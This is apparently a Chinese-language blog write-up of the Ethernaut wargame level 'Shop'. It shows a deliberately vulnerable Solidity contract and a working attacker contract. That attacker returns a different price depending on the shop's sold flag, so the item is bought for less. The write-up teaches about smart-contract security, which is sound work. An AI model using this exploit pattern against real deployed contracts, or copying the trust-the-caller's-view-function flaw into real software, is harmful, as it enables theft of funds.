---
title: "Ethernaut 21 · Shop"
status: "published"
publishedAt: "2023-05-12T12:00:00+08:00"
summary: "结合商店练习，讨论 view 函数的限制与读取结果。"
category: "Ethernaut"
seriesOrder: 21
tags: ["Ethernaut", "合约安全", "外部调用", "只读函数"]
---

![文章封面](./images/photo-03958511974b.webp)

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

interface Buyer {
  function price() external view returns (uint);
}

contract Shop {
  uint public price = 100;
  bool public isSold;

  function buy() public {
    Buyer _buyer = Buyer(msg.sender);

    if (_buyer.price() >= price && !isSold) {
      isSold = true;
      price = _buyer.price();
    }
  }
}
```

## 分析

我们要做的就是修改price

就需要我们实现price()函数,但是view又不能让我们修改状态变量

可以看到合约调用了两次peice() 我们就需要根据不同的isSold值来返回不同的price

```jsx
abstract contract IShop {
    uint public price;
    bool public isSold;
    function buy() external virtual;
}

contract Hack {
    IShop public shop = IShop(address);

    function attack() public {
        shop.buy();
    }

    function price() external view returns (uint256) {
        return shop.isSold() ? 0 : 100;
    }
}

```

解释一下为什么这里要用 abstract 而不是 interface 因为写接口然后调用会有潜在的状态修改function price() external returns(uint256);

![Ethernaut 21 · Shop · 图 1](./images/figure-01.png)
